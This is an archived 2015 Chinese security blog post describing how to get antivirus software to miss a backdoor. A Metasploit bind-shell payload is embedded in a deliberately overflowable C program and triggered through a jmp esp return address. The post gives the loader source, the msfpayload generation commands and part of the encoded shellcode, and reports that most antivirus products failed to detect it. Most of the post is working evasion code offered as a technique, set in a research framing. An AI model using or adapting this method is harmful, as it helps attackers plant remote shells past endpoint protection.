---
title: 通过溢出漏洞绕过杀毒防护
author: Chu
blog_name: Chu's BLoG
blog_url: https://sh3ll.me/
source_url: https://sh3ll.me/posts/bypass-av-with-exploit
published_at: '2015-09-03'
archived_at: '2026-12-29'
category: 04-vuln-research
tags:
- Chu
- 网络安全
- 编程开发
summary: Chu 的博客
license: 版权归原作者所有
content_hash: sha256:f352a654f988c2993cd037748d793d5693a9e649b684a62799c277b6e763576d
---

> **原文标题**：通过溢出漏洞绕过杀毒防护
> **作者 / 博客**：Chu（[Chu's BLoG](https://sh3ll.me/)）
> **原文链接**：<https://sh3ll.me/posts/bypass-av-with-exploit>
> **发布日期**：2015-09-03 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

发布时间: 2015-09-03 18:45
更新时间: 2015-09-03 18:45

## 思路

通过编写一具有溢出漏洞的程序，并将恶意代码写入 shellcode 中，溢出后执行 shellcode 可以绕过杀毒软件的防护。

## 测试环境

- Platform：Windows XP SP3
- Compiler：VC 6.0

## 测试代码

构造如下漏洞代码加载 shellcode：

```c
#include <stdio.h>
#include <string.h>

void overflow(char * input)
{
	char buf[4];
	strcpy(buf, input);
}

void main()
{
	char shellcode[] = "AAAAAAAA"
"\x7b\x46\x86\x7c"			//jmp esp
"\x90\x90\x90\x90"
"\x90\x90\x90\x90"
"\x90\x90\x90\x90"
"\x90\x90\x90\x90"
"\x90\x90\x90\x90"

"shellcode"

"\x90\x90\x90\x90"
"\x90\x90\x90\x90"
"\x90\x90\x90\x90"
"\x90\x90\x90\x90"
"\x90\x90\x90\x90";

	overflow(shellcode);
}
```

首先，通过 msfpayload 生成一 payload，进行查杀，发现大部分杀毒都会报毒：

![](./images/01.webp)

生成 shellcode，并填入源码中：

```shell
msf > use payload/windows/shell/bind_tcp
msf payload(bind_tcp) > generate -b '\x00' -t c
/*
 * windows/shell/bind_tcp - 312 bytes (stage 1)
 * http://www.metasploit.com
 * Encoder: x86/shikata_ga_nai
 * VERBOSE=false, LPORT=4444, RHOST=,
 * PayloadUUIDTracking=false, EnableStageEncoding=false,
 * StageEncoderSaveRegisters=, StageEncodingFallback=true,
 * PrependMigrate=false, EXITFUNC=none, InitialAutoRunScript=,
 * AutoRunScript=
 */
unsigned char buf[] =
"\xbd\x81\xf6\x2c\x43\xd9\xe9\xd9\x74\x24\xf4\x58\x31\xc9\xb1"
"\x48\x83\xc0\x04\x31\x68\x0f\x03\x68\x8e\x14\xd9\xbf\x78\x5a"
"\x22\x40\x78\x3b\xaa\xa5\x49\x7b\xc8\xae\xf9\x4b\x9a\xe3\xf5"
"\x20\xce\x17\x8e\x45\xc7\x18\x27\xe3\x31\x16\xb8\x58\x01\x39"

···
```

编译后发现成功绕过绝大多数杀毒软件：

![](./images/02.webp)

成功返回 shell（test with 360）：

![](./images/03.webp)

![](./images/04.webp)

## 其他

@糖果师傅说这个思路在 02 年的时候就已经被提出来个，但是不知道为什么还是可以用，估计原因是杀毒软件还是偏向于静态查杀？

附 2002 年 Xcon 上的相关资料：[溢出植入型木马（后门）的原型实现](http://www.xfocus.net/projects/Xcon/2002/Xcon2002_flashsky.pdf)
